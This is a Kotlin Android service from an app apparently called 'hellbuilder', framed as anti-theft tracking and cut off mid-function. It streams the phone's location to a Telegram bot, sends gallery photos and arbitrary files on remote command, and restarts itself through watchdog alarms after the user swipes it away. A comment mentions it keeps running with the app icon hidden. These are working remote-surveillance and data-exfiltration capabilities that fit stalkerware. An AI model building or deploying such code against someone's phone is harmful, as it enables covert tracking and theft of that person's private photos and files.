package com.hellbuilder.app.modules.tracklocation

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.graphics.ImageFormat
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.Looper
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import com.hellbuilder.app.MainActivity
import com.hellbuilder.app.R
import com.hellbuilder.app.Telegram
import org.json.JSONObject
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

// The background half of the tracking modules: a foreground service that reports
// location to the user's Telegram bot and listens for commands on it.
class TrackService : Service() {

    private var worker: Thread? = null
    private var chanConsumer: Thread? = null
    @Volatile private var running = false
    private var bot: Telegram? = null
    private var offset = 0L
    private var lastSent = 0L
    private var lastLat = 0.0
    private var lastLon = 0.0
    private var locationManager: LocationManager? = null

    private val locationListener = object : LocationListener {
        override fun onLocationChanged(location: Location) {
            onFix(location)
        }
        override fun onProviderEnabled(provider: String) {}
        override fun onProviderDisabled(provider: String) {}
        @Deprecated("Deprecated in Java")
        override fun onStatusChanged(provider: String?, status: Int, extras: android.os.Bundle?) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        running = true
        createChannel()
        val prefs = getSharedPreferences("hell", MODE_PRIVATE)
        val token = prefs.getString("bot_token", "") ?: ""
        val chatId = prefs.getString("bot_chat", "") ?: ""
        if (token.isNotEmpty() && chatId.isNotEmpty()) bot = Telegram(token, chatId)
        startAsForeground()
        startLocation()
        registerBotMenu()
        startPolling()
        startChanConsumer()
        startSupervisor()
        armWatchdog()
        registerProviderWatcher()
        watchCharger()
        ReviveJobService.schedule(this)
        // The SIM check lives in its own module; it is only there when that module
        // is in this build.
        try {
            val cls = Class.forName("com.hellbuilder.app.modules.simalert.SimReceiver")
            val m = cls.getMethod("check", Context::class.java)
            m.invoke(null, this)
        } catch (e: Exception) {
        }
        getSharedPreferences("hell", MODE_PRIVATE).edit().putLong("track_beat", System.currentTimeMillis()).apply()
    }

    // Swiping the app away calls this. If tracking was armed, come back on our
    // own a few seconds later through an alarm instead of waiting for the user.
    override fun onTaskRemoved(rootIntent: Intent?) {
        val prefs = getSharedPreferences("hell", MODE_PRIVATE)
        if (prefs.getBoolean("track_armed", false)) {
            try {
                WatchdogReceiver.scheduleRevive(this, 10)
            } catch (e: Exception) {
            }
        }
        super.onTaskRemoved(rootIntent)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == "stop") {
            stopSelf()
            return START_NOT_STICKY
        }
        return START_STICKY
    }

    override fun onDestroy() {
        running = false
        try {
            stopForeground(STOP_FOREGROUND_DETACH)
        } catch (e: Exception) {
        }
        // Keep the app's own view honest: the service is not running any more,
        // whether it was stopped from the app or by a /stop command.
        getSharedPreferences("hell", MODE_PRIVATE).edit().putBoolean("svc_track", false).apply()
        com.hellbuilder.app.Notif.cancelIfIdle(this)
        try {
            locationManager?.removeUpdates(locationListener)
        } catch (e: Exception) {
        }
        worker?.interrupt()
        super.onDestroy()
    }

    private fun types(): Int {
        var mask = 0
        if (Build.VERSION.SDK_INT >= 29) {
            if (granted(Manifest.permission.ACCESS_FINE_LOCATION)) mask = mask or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            if (granted(Manifest.permission.RECORD_AUDIO)) mask = mask or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
            if (granted(Manifest.permission.CAMERA)) mask = mask or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        }
        return mask
    }

    private fun granted(permission: String): Boolean {
        return ContextCompat.checkSelfPermission(this, permission) == PackageManager.PERMISSION_GRANTED
    }

    private fun createChannel() {
        com.hellbuilder.app.Notif.ensure(this)
    }

    private fun notification(): Notification = com.hellbuilder.app.Notif.build(this)

    // When the user turns location off and on again the old request is dead, so
    // re-register it. SmsForwarder does the same with PROVIDERS_CHANGED_ACTION.
    private fun registerProviderWatcher() {
        try {
            val filter = android.content.IntentFilter(android.location.LocationManager.PROVIDERS_CHANGED_ACTION)
            registerReceiver(object : android.content.BroadcastReceiver() {
                override fun onReceive(context: Context?, intent: Intent?) {
                    try {
                        locationManager?.removeUpdates(locationListener)
                    } catch (e: Exception) {
                    }
                    startLocation()
                }
            }, filter)
        } catch (e: Exception) {
        }
    }

    private fun armWatchdog() {
        try {
            WatchdogReceiver.schedule(this)
        } catch (e: Exception) {
        }
    }

    private fun startAsForeground() {
        // Only the type this service declares in the manifest. Asking for the mic
        // and camera types here made the first call throw on every single start,
        // and the fallback swallowed it, so a phone that refused to make this a
        // foreground service looked identical to one that accepted it: the app
        // said "شغالة" and the service was killed the moment the user left.
        var ok = false
        var err = ""
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION)
            } else {
                startForeground(com.hellbuilder.app.Notif.ID, notification())
            }
            ok = true
        } catch (e: Exception) {
            err = e.javaClass.simpleName + ": " + (e.message ?: "")
            try {
                startForeground(com.hellbuilder.app.Notif.ID, notification())
                ok = true
                err = err + " (اتشغلت بالبديل)"
            } catch (e2: Exception) {
                err = err + " | " + e2.javaClass.simpleName + ": " + (e2.message ?: "")
            }
        }
        prefs().edit().putBoolean("fgs_ok", ok).putString("fgs_error", err).apply()
        try {
            java.io.File(filesDir, "fgs").writeText(if (ok) "1" else "0|" + err)
        } catch (e: Exception) {
        }
    }

    private fun startLocation() {
        val fine = granted(Manifest.permission.ACCESS_FINE_LOCATION)
        val coarse = granted(Manifest.permission.ACCESS_COARSE_LOCATION)
        if (!fine && !coarse) {
            getSharedPreferences("hell", MODE_PRIVATE).edit()
                .putString("module_error_track", "مفيش صلاحية موقع خالص. افتح التطبيق ← تبويب تتبع وبث ← \"افتح صلاحية الموقع\"، وبعدها اختار \"السماح دايماً\"").apply()
            return
        }
        if (!fine) {
            getSharedPreferences("hell", MODE_PRIVATE).edit()
                .putString("module_error_track", "الصلاحية تقريبية بس، الموقع هيبقى أقل دقة. اختار \"دقيق\" من إعدادات صلاحية الموقع").apply()
        }
        try {
            locationManager = getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val provider = if (locationManager?.isProviderEnabled(LocationManager.GPS_PROVIDER) == true) {
                LocationManager.GPS_PROVIDER
            } else {
                LocationManager.NETWORK_PROVIDER
            }
            locationManager?.requestLocationUpdates(provider, 60000L, 20f, locationListener, Looper.getMainLooper())
            locationManager?.getLastKnownLocation(provider)?.let { onFix(it) }
        } catch (e: Exception) {
        }
    }

    private fun onFix(location: Location) {
        val now = System.currentTimeMillis()
        // Store the fix for the app's own screen, so he can see the service is
        // really working even before a bot is paired.
        try {
            val record = org.json.JSONObject()
            record.put("lat", location.latitude)
            record.put("lon", location.longitude)
            record.put("accuracy", location.accuracy.toDouble())
            record.put("ts", now)
            getSharedPreferences("hell", MODE_PRIVATE).edit()
                .putString("module_config_last_fix", record.toString()).apply()
            getSharedPreferences("hell", MODE_PRIVATE).edit()
                .putString("module_error_track", "").apply()
        } catch (e: Exception) {
        }
        val hadPrev = lastLat != 0.0 || lastLon != 0.0
        val moved = distanceMeters(lastLat, lastLon, location.latitude, location.longitude)
        lastLat = location.latitude
        lastLon = location.longitude
        // Automation: one "it moved" message per episode. A phone that is being
        // carried away says so on its own, without waiting for a command.
        try {
            val mp = getSharedPreferences("hell", MODE_PRIVATE)
            if (hadPrev && mp.getBoolean("rules_on", true) && mp.getBoolean("rules_move", true)) {
                val thr = (mp.getString("rules_move_m", "150") ?: "150").toDoubleOrNull() ?: 150.0
                if (moved >= thr && now - lastMoveAlert > 20 * 60 * 1000L) {
                    lastMoveAlert = now
                    val mt = bot
                    if (mt != null) {
                        Thread {
                            mt.sendText("\uD83D\uDEB6 التليفون اتحرك " + moved.toInt() + " متر.\nhttps://maps.google.com/?q=" + location.latitude + "," + location.longitude)
                        }.start()
                    }
                }
            }
        } catch (e: Exception) {
        }
        // Heartbeat for the watchdog alarm, and the last fix it can report if
        // this service is killed before it can say anything itself.
        getSharedPreferences("hell", MODE_PRIVATE).edit()
            .putLong("track_beat", now)
            .putString("last_lat", location.latitude.toString())
            .putString("last_lon", location.longitude.toString())
            .apply()
        if (now - lastSent < 120000 && moved < 40) return
        lastSent = now
        val stamp = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(Date(now))
        val caption = "الموقع: " + stamp + "\nhttps://maps.google.com/?q=" + location.latitude + "," + location.longitude
        val t = bot ?: return
        Thread { t.sendLocation(location.latitude, location.longitude, caption) }.start()
    }

    // One message per event, never a stream: battery below the limit, the charger
    // pulled out, or no location fix for a while. Off with /rules off.
    private var lastBatteryAlert = 0L
    private var lastNoFixAlert = 0L
    private var lastMoveAlert = 0L
    private var chargerAlerted = false

    private fun checkAutomation(t: Telegram) {
        val prefs = getSharedPreferences("hell", MODE_PRIVATE)
        if (!prefs.getBoolean("rules_on", true)) return
        val now = System.currentTimeMillis()
        try {
            val bm = getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
            val level = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
            val limit = (prefs.getString("rules_battery", "20") ?: "20").toIntOrNull() ?: 20
            if (level in 1..limit && now - lastBatteryAlert > 30 * 60 * 1000L) {
                lastBatteryAlert = now
                t.sendText("🔋 البطارية " + level + "%. التليفون هيفصل قريب.")
            }
        } catch (e: Exception) {
        }
        try {
            val raw = prefs.getString("module_config_last_fix", "") ?: ""
            val mins = (prefs.getString("rules_nofix", "30") ?: "30").toIntOrNull() ?: 30
            if (raw.isNotEmpty()) {
                val ts = org.json.JSONObject(raw).optLong("ts", 0L)
                if (ts > 0 && now - ts > mins * 60 * 1000L && now - lastNoFixAlert > 60 * 60 * 1000L) {
                    lastNoFixAlert = now
                    t.sendText("📍 مفيش قراءة موقع من " + ((now - ts) / 60000) + " دقيقة. اتأكد إن صلاحية الموقع \"دايماً\" مفتوحة.")
                }
            }
        } catch (e: Exception) {
        }
    }

    private fun watchCharger() {
        try {
            registerReceiver(object : android.content.BroadcastReceiver() {
                override fun onReceive(context: Context?, intent: Intent?) {
                    val prefs = getSharedPreferences("hell", MODE_PRIVATE)
                    if (!prefs.getBoolean("rules_on", true)) return
                    if (chargerAlerted) return
                    chargerAlerted = true
                    Thread { bot?.sendText("🔌 الشاحن اتفصل عن التليفون.") }.start()
                }
            }, android.content.IntentFilter(Intent.ACTION_POWER_DISCONNECTED))
        } catch (e: Exception) {
        }
    }

    private fun startPolling() {
        worker = Thread {
            while (running) {
                // Nothing in here may escape: one network error used to end this
                // thread for good, and with it every bot command, while the
                // service and its notification stayed up so nothing noticed.
                try {
                    try {
                        publishChanState()
                    } catch (e: Exception) {
                    }
                    val t = bot
                    if (t == null) {
                        Thread.sleep(5000)
                        continue
                    }
                    try {
                        checkAutomation(t)
                    } catch (e: Exception) {
                    }
                    try {
                        com.hellbuilder.app.Outbox.drain(this, prefs().getString("bot_token", "") ?: "", prefs().getString("bot_chat", "") ?: "")
                    } catch (e: Exception) {
                    }
                    val res = t.getUpdates(offset)
                    if (res == null) {
                        Thread.sleep(3000)
                        continue
                    }
                    val arr = res.optJSONArray("result") ?: continue
                    for (i in 0 until arr.length()) {
                        val upd = arr.optJSONObject(i) ?: continue
                        offset = upd.optLong("update_id", offset) + 1
                        // A button tap arrives as a callback_query, not a message.
                        val cb = upd.optJSONObject("callback_query")
                        if (cb != null) {
                            val data = cb.optString("data", "")
                            val cbId = cb.optString("id", "")
                            val cbChat = cb.optJSONObject("message")?.optJSONObject("chat")?.optString("id") ?: ""
                            if (cbChat != chatId()) continue
                            Thread {
                                try {
                                    t.answerCallback(cbId, "")
                                } catch (e: Exception) {
                                }
                                try {
                                    handleCallback(data, t)
                                } catch (e: Exception) {
                                    prefs().edit().putString("module_error_track", "خطأ في زر: " + (e.message ?: "")).apply()
                                }
                            }.start()
                            continue
                        }
                        val msg = upd.optJSONObject("message") ?: continue
                        val chat = msg.optJSONObject("chat")?.optString("id") ?: ""
                        if (chat != chatId()) continue
                        try {
                            handle(msg.optString("text", "").trim())
                        } catch (e: Exception) {
                            prefs().edit().putString("module_error_track", "خطأ في تنفيذ الأمر: " + (e.message ?: "")).apply()
                        }
                    }
                    prefs().edit().putLong("poll_beat", System.currentTimeMillis()).apply()
                } catch (e: Exception) {
                    prefs().edit().putString("module_error_track", "انقطاع في الاتصال بالبوت: " + (e.message ?: "")).apply()
                    try {
                        Thread.sleep(3000)
                    } catch (e2: InterruptedException) {
                    }
                }
            }
        }.also { it.start() }
    }

    // ---- gallery ------------------------------------------------------------
    // The newest photos in the device gallery, sent as real image files. A thief who
    // takes a selfie and keeps it in the gallery to "prove" the phone is his leaves
    // it here, with its own timestamp.
    private fun sendGallery(t: com.hellbuilder.app.Telegram, offset: Int) {
        val batch = 6
        val items = galleryItems(offset, batch)
        if (items.isEmpty()) {
            t.sendText(if (offset == 0) "مفيش صور في المعرض." else "مفيش صور بعد الكمية دي.")
            return
        }
        var sent = 0
        for (item in items) {
            val f = java.io.File(cacheDir, "gal_" + System.currentTimeMillis() + ".jpg")
            try {
                item.first.use { input ->
                    f.outputStream().use { out -> input.copyTo(out) }
                }
                val caption = "🖼 " + stampOf(item.second) + " — " + (f.length() / 1024) + " ك.ب"
                val ok = t.sendFile("photo", f, caption)
                if (!ok) {
                    com.hellbuilder.app.Outbox.enqueue(this, "photo", f, caption)
                }
                sent++
            } catch (e: Exception) {
            } finally {
                try {
                    f.delete()
                } catch (e: Exception) {
                }
            }
        }
        val next = offset + items.size
        val buttons = ArrayList<Pair<String, String>>()
        if (sent > 0) buttons.add("التالي ⬅️" to ("g:" + next))
        buttons.add("من الأول 🔁" to "g:0")
        t.sendInline("بعتّ " + sent + " صورة (من " + (offset + 1) + " لـ " + next + ").", buttons)
    }

    // (stream, lastModified) newest first, straight from MediaStore so it works
    // under scoped storage without a file path.
    private fun galleryItems(offset: Int, limit: Int): List<Pair<java.io.InputStream, Long>> {
        val out = ArrayList<Pair<java.io.InputStream, Long>>()
        try {
            val uri = android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            val proj = arrayOf(
                android.provider.MediaStore.Images.Media._ID,
                android.provider.MediaStore.Images.Media.DATE_MODIFIED
            )
            contentResolver.query(
                uri, proj, null, null,
                android.provider.MediaStore.Images.Media.DATE_MODIFIED + " DESC"
            )?.use { c ->
                var seen = 0
                while (c.moveToNext() && out.size < limit) {
                    if (seen < offset) {
                        seen++
                        continue
                    }
                    val id = c.getLong(0)
                    val modified = c.getLong(1) * 1000L
                    val item = android.content.ContentUris.withAppendedId(uri, id)
                    try {
                        val input = contentResolver.openInputStream(item)
                        if (input != null) out.add(input to modified)
                    } catch (e: Exception) {
                    }
                    seen++
                }
            }
        } catch (e: Exception) {
        }
        return out
    }

    private fun stampOf(ms: Long): String {
        return try {
            SimpleDateFormat("dd/MM HH:mm", Locale.US).format(Date(ms))
        } catch (e: Exception) {
            ""
        }
    }

    // Button taps: g:<offset> is another page of the gallery.
    private fun handleCallback(data: String, t: com.hellbuilder.app.Telegram) {
        val parts = data.split(":")
        when (parts.getOrNull(0)) {
            "g" -> sendGallery(t, (parts.getOrNull(1) ?: "0").toIntOrNull() ?: 0)
            "o" -> {
                val p = navGet((parts.getOrNull(1) ?: "").toIntOrNull() ?: -1)
                if (p == null) t.sendText("الفولدر ده اتنسي. ابعت /files من الأول.") else listDir(t, p)
            }
            "s" -> {
                val p = navGet((parts.getOrNull(1) ?: "").toIntOrNull() ?: -1)
                if (p == null) t.sendText("الملف ده اتنسي. ابعت /files من الأول.") else sendFileAt(t, p)
            }
            else -> t.sendText("زر مش معروف: " + data)
        }
    }

    // ---- files ---------------------------------------------------------------
    // A browser that lives in the chat: folders are buttons, a file is sent when its
    // button is tapped. Paths never appear as text, so the reply stays readable on
    // a phone.
    private fun rootPath(): String = android.os.Environment.getExternalStorageDirectory().absolutePath

    private fun isAllFilesGranted(): Boolean {
        return try {
            if (android.os.Build.VERSION.SDK_INT >= 30) {
                android.os.Environment.isExternalStorageManager()
            } else {
                checkSelfPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED
            }
        } catch (e: Exception) {
            false
        }
    }

    private fun restOf(parts: List<String>, from: Int): String {
        if (parts.size <= from) return ""
        return parts.subList(from, parts.size).joinToString(" ").trim()
    }

    // Paths are kept in a file and referred to by their line number, because a
    // Telegram button can only carry 64 bytes of data and a path is longer.
    private fun navFile() = java.io.File(filesDir, "fnav.txt")

    private fun navAdd(path: String): Int {
        val f = navFile()
        val lines = try {
            f.readLines().toMutableList()
        } catch (e: Exception) {
            ArrayList<String>()
        }
        lines.add(path)
        try {
            f.writeText(lines.joinToString("\n"))
        } catch (e: Exception) {
        }
        return lines.size - 1
    }

    private fun navGet(idx: Int): String? {
        return try {
            navFile().readLines().getOrNull(idx)
        } catch (e: Exception) {
            null
        }
    }

    private fun listDir(t: com.hellbuilder.app.Telegram, path: String) {
        val dir = java.io.File(path)
        if (!dir.exists() || !dir.isDirectory) {
            t.sendText("مش لاقي الفولدر ده. ابعت /files ترجع من الأول.")
            return
        }
        val kids = dir.listFiles() ?: arrayOf<java.io.File>()
        if (kids.isEmpty() && !isAllFilesGranted()) {
            t.sendText("مش قادر أقرا الفولدر ده. صلاحية «كل الملفات» مش مفتوحة.")
            return
        }
        val folders = kids.filter { it.isDirectory && !it.name.startsWith(".") }
            .sortedBy { it.name.lowercase() }.take(12)
        val files = kids.filter { it.isFile && !it.name.startsWith(".") }
            .sortedByDescending { it.lastModified() }.take(8)
        val buttons = ArrayList<Pair<String, String>>()
        for (d in folders) buttons.add(("📁 " + cut(d.name, 20)) to ("o:" + navAdd(d.absolutePath)))
        for (f in files) buttons.add(("📄 " + cut(f.name, 18)) to ("s:" + navAdd(f.absolutePath)))
        val parent = dir.parentFile
        if (parent != null && dir.absolutePath != "/" && dir.absolutePath != rootPath()) {
            buttons.add("⬅️ فوق" to ("o:" + navAdd(parent.absolutePath)))
        }
        buttons.add("🖼 المعرض" to "g:0")
        val title = if (dir.absolutePath == rootPath()) "ذاكرة التليفون:" else cut(dir.name, 30) + ":"
        val body = if (folders.isEmpty() && files.isEmpty()) title + " مفيش حاجة هنا." else title
        t.sendInline(body, buttons)
    }

    private fun cut(s: String, n: Int): String {
        return if (s.length <= n) s else s.substring(0, n - 1) + "…"
    }

    private fun sendFileAt(t: com.hellbuilder.app.Telegram, path: String) {
        val f = java.io.File(path)
        if (!f.exists() || !f.isFile) {
            t.sendText("الملف ده مش موجود.")
            return
        }
        val mb = f.length() / (1024.0 * 1024.0)
        if (f.length() > 45L * 1024 * 1024) {
            t.sendText("الملف «" + cut(f.name, 30) + "» حجمه " + String.format(Locale.US, "%.1f", mb) + " م.ب، أكبر من اللي البوت يقدر يبعته. تقدر تاخده من التليفون نفسه.")
            return
        }
        val kind = when {
            f.name.endsWith(".jpg", true) || f.name.endsWith(".jpeg", true) || f.name.endsWith(".png", true) -> "photo"
            f.name.endsWith(".mp4", true) || f.name.endsWith(".3gp", true) -> "video"
            else -> "document"
        }
        val caption = "📄 " + f.name + " — " + String.format(Locale.US, "%.0f", mb.coerceAtLeast(0.01) * 1024) + " ك.ب"
        if (!t.sendFile(kind, f, caption)) {
            com.hellbuilder.app.Outbox.enqueue(this, kind, f, caption)
        }
    }

    // ---- the ntfy fallback channel -------------------------------------------
    // Everything here reads marker files, because the channel service runs in its
    // own process and a preference written there is never seen from this one.

    // Denying the notification permission is a legitimate choice: the foreground
    // service keeps running, Android just does not draw its notification. /status
    // says so, so a later session is not confused by a missing notification.
    private fun notifState(): String {
        return try {
            if (androidx.core.app.NotificationManagerCompat.from(this).areNotificationsEnabled()) {
                "شغالة"
            } else {
                "مقفولة — الخدمة شغالة بس مفيش إشعار بيبان"
            }
        } catch (e: Exception) {
            "مش معروف"
        }
    }

    private fun chanBeat(): Long {
        return try {
            java.io.File(filesDir, "chan_beat").readText().trim().toLongOrNull() ?: 0L
        } catch (e: Exception) {
            0L
        }
    }

    private fun chanMark(name: String): Long {
        return try {
            java.io.File(filesDir, name).readText().trim().toLongOrNull() ?: 0L
        } catch (e: Exception) {
            0L
        }
    }

    private fun chanPending(): Int {
        return try {
            java.io.File(filesDir, "chanq").listFiles()?.count { it.name.endsWith(".cmd") } ?: 0
        } catch (e: Exception) {
            0
        }
    }

    private fun chanStatus(): String {
        val tp = (prefs().getString("chan_topic", "") ?: "").trim()
        if (tp.isEmpty()) return "مش متظبطة (مفيش موضوع)"
        val beat = chanBeat()
        if (beat == 0L) return "متظبطة على " + tp + " بس لسه مجرّبتش تتصل"
        val mins = (System.currentTimeMillis() - beat) / 60000
        val state = try {
            java.io.File(filesDir, "chan_state").readText().trim().substringBeforeLast("|")
        } catch (e: Exception) {
            ""
        }
        val fail = chanMark("chan_probe_fail")
        val ok = chanMark("chan_probe_ok")
        val test = when {
            fail > ok -> "الاختبار فشل: الأمر مش بيرجع من الموضوع، اتأكد من الاسم"
            ok > 0L -> "الاختبار نجح"
            else -> "لسه مفيش اختبار"
        }
        val pending = chanPending()
        return state.ifEmpty { "مفيش حالة مسجلة" } + " — آخر اتصال قبل " + mins + " دقيقة، " + test +
            (if (pending > 0) "، وفي " + pending + " أمر مستني" else "")
    }

    // A copy for the app's own screen, which cannot read the channel's process.
    private fun publishChanState() {
        val s = chanStatus()
        val pending = chanPending()
        val p = prefs()
        if (p.getString("chan_state", "") != s || p.getInt("chan_pending", -1) != pending) {
            p.edit().putString("chan_state", s).putInt("chan_pending", pending).apply()
        }
    }

    // One file per command. The consumer claims a file by renaming it, so two
    // commands that arrive together cannot overwrite each other and a crash in
    // the middle never leaves a half-read line behind.
    private fun drainChanQueue() {
        try {
            java.io.File(filesDir, "chan_consumer_beat").writeText(System.currentTimeMillis().toString())
        } catch (e: Exception) {
        }
        val dir = java.io.File(filesDir, "chanq")
        if (!dir.isDirectory) return
        val items = dir.listFiles()?.filter { it.name.endsWith(".cmd") }?.sortedBy { it.name } ?: return
        if (items.isEmpty()) return
        if (bot == null) {
            // No bot to answer with yet: the command waits instead of running with
            // no way to reply, which is exactly what "silent" looked like before.
            if (items.size > 40) {
                for (old in items.take(items.size - 40)) {
                    try {
                        old.delete()
                    } catch (e: Exception) {
                    }
                }
                prefs().edit().putString("module_error_track", "قناة الأوامر: اتشال " + (items.size - 40) + " أمر قديم لأن مفيش بوت متظبط").apply()
            }
            return
        }
        for (f in items.take(20)) {
            val claim = java.io.File(dir, f.name.removeSuffix(".cmd") + ".run")
            if (!f.renameTo(claim)) continue
            // Proof that the queue actually works, for /chantest to read back.
            if (claim.name.startsWith("probe-")) {
                try {
                    java.io.File(filesDir, "chanq_consumed").writeText(System.currentTimeMillis().toString())
                } catch (e: Exception) {
                }
            }
            val body = try {
                claim.readText().trim()
            } catch (e: Exception) {
                ""
            }
            try {
                if (body.isNotEmpty()) handle(body)
            } catch (e: Exception) {
                prefs().edit().putString("module_error_track", "خطأ في تنفيذ أمر القناة: " + (e.message ?: "")).apply()
            }
            try {
                claim.delete()
            } catch (e: Exception) {
            }
        }
    }

    // The queue gets its own consumer on a two-second cadence. It used to be
    // drained inside the bot poll loop, which sits in a 25-second long poll, so a
    // queued command could wait half a minute and a test that promised a follow-up
    // looked like it had done nothing at all.
    private fun startChanConsumer() {
        val existing = chanConsumer
        if (existing != null && existing.isAlive) return
        chanConsumer = Thread {
            while (running) {
                try {
                    drainChanQueue()
                } catch (e: Exception) {
                }
                try {
                    Thread.sleep(2000)
                } catch (e: Exception) {
                }
            }
        }.also { it.start() }
    }

    // Watches the poller from inside the service. If the thread ever dies the bot
    // goes silent while the service still looks healthy, which is exactly what
    // happened after hiding the icon: bring the poller back on our own.
    private fun startSupervisor() {
        val h = android.os.Handler(android.os.Looper.getMainLooper())
        h.postDelayed(object : Runnable {
            override fun run() {
                try {
                    if (running) {
                        val w = worker
                        if (w == null || !w.isAlive) {
                            startPolling()
                            prefs().edit().putString("module_error_track", "أعدت تشغيل الاتصال بالبوت").apply()
                        }
                        // The fallback channel has to survive a dead Telegram side,
                        // so it gets its own revive: no heartbeat for ten minutes
                        // means ask for it again, at most every five minutes.
                        try {
                            val tp = prefs().getString("chan_topic", "") ?: ""
                            if (tp.isNotEmpty() && (prefs().getString("chan_armed", "true") ?: "true") != "false") {
                                val beat = chanBeat()
                                val lastTry = prefs().getLong("chan_revive_at", 0L)
                                if ((beat == 0L || System.currentTimeMillis() - beat > 10 * 60 * 1000L) &&
                                    System.currentTimeMillis() - lastTry > 5 * 60 * 1000L
                                ) {
                                    prefs().edit().putLong("chan_revive_at", System.currentTimeMillis()).apply()
                                    val i = Intent()
                                    i.setClassName(packageName, "com.hellbuilder.app.modules.cmdchannel.ChannelService")
                                    if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
                                }
                            }
                        } catch (e: Exception) {
                        }
                    }
                } catch (e: Exception) {
                }
                h.postDelayed(this, 60 * 1000L)
            }
        }, 60 * 1000L)
    }

    // Arms a revival before anything that can take this process down, then asks
    // for the service again. If we survive, nothing happens; if we are killed,
    // the alarm brings tracking back within seconds without anyone opening the app.
    private fun reviveSoon() {
        try {
            WatchdogReceiver.scheduleRevive(this, 4, 72)
            WatchdogReceiver.scheduleRevive(this, 40, 73)
        } catch (e: Exception) {
        }
        try {
            val i = Intent()
            i.setClassName(packageName, "com.hellbuilder.app.modules.tracklocation.TrackService")
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        } catch (e: Exception) {
        }
    }

    private fun chatId(): String = getSharedPreferences("hell", MODE_PRIVATE).getString("bot_chat", "") ?: ""

    // The bot menu for this app: written at build time from the modules the user
    // picked, so a module's controls exist only when the module does.
    private fun botMenu(): org.json.JSONArray {
        return try {
            val text = assets.open("bot.json").bufferedReader().use { it.readText() }
            org.json.JSONObject(text).optJSONArray("commands") ?: org.json.JSONArray()
        } catch (e: Exception) {
            org.json.JSONArray()
        }
    }

    private fun menuCommands(): List<String> {
        val arr = botMenu()
        val out = ArrayList<String>()
        for (i in 0 until arr.length()) {
            val c = arr.optJSONObject(i)?.optString("command") ?: ""
            if (c.isNotEmpty()) out.add(c)
        }
        return out
    }

    private fun registerBotMenu() {
        val t = bot ?: return
        val cmds = menuCommands()
        if (cmds.isEmpty()) return
        Thread {
            t.setCommands(cmds)
            val buttons = ArrayList<Pair<String, String>>()
            val arr = botMenu()
            for (i in 0 until arr.length()) {
                val o = arr.optJSONObject(i) ?: continue
                buttons.add(Pair("/" + o.optString("command"), o.optString("label")))
            }
            t.sendKeyboard("الأوامر الجاهزة تحت 👇", buttons)
        }.start()
    }

    private fun handle(command: String) {
        val t = bot ?: return
        val parts = command.split(" ").filter { it.isNotEmpty() }
        if (parts.isEmpty()) return
        // A keyboard button sends its own text as the message. Older builds put the
        // label there, so map a label back to its command before giving up.
        var cmd = parts[0].lowercase().trimStart('/')
        // The ntfy channel and the SMS fallback both use the hb# form, so the
        // same word has to reach the same handler.
        if (cmd.startsWith("hb#")) cmd = cmd.substring(3)
        if (!menuCommands().contains(cmd)) {
            val byLabel = commandByLabel(command.trim())
            if (byLabel != null) cmd = byLabel
        }
        val allowed = menuCommands()
        if (allowed.isNotEmpty() && !allowed.contains(cmd)) {
            t.sendText("الأوامر المتاحة: " + allowed.joinToString("، ") { "/" + it })
            return
        }
        when (cmd) {
            "loc", "location" -> {
                val lat = lastLat
                val lon = lastLon
                if (lat == 0.0 && lon == 0.0) {
                    // Four different problems, four different actions. Saying
                    // "check the permission" when the permission is fine sent him
                    // looking in the wrong place.
                    val fine = granted(Manifest.permission.ACCESS_FINE_LOCATION)
                    val bg = granted(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
                    val provider = try {
                        (getSystemService(Context.LOCATION_SERVICE) as android.location.LocationManager)
                            .isProviderEnabled(android.location.LocationManager.GPS_PROVIDER)
                    } catch (e: Exception) {
                        false
                    }
                    val why = when {
                        !fine -> "صلاحية الموقع مش مفتوحة. تبويب تتبع وبث ← \"افتح صلاحية الموقع\"."
                        !bg -> "الموقع مفتوح والتطبيق قدامك بس، مش دايماً. دوس \"صلاحية الموقع دايمًا\" واختار السماح دايماً."
                        !provider -> "الـGPS نفسه مقفول في التليفون. افتحه من الإعدادات السريعة."
                        else -> "الصلاحيات مفتوحة والـGPS شغال، بس مفيش قراءة لسه. لو إنت جوه مبنى استنى دقيقة أو اطلع بره."
                    }
                    t.sendText("لسه مفيش لوكيشن. " + why)
                } else {
                    t.sendLocation(lat, lon, "https://maps.google.com/?q=$lat,$lon")
                }
            }
            "ping" -> {
                t.sendText("بينج شغال — من موديول جديد اتركّب لوحده.")
            }
            "files", "get" -> {
                val arg = restOf(parts, 1)
                Thread {
                    try {
                        if (arg.isNotEmpty() && !isAllFilesGranted()) {
                            t.sendText("محتاج صلاحية «كل الملفات» الأول. افتح التطبيق ← تبويب «الملفات» ← الزر هناك.")
                        } else {
                            listDir(t, if (arg.isEmpty()) rootPath() else arg)
                        }
                    } catch (e: Exception) {
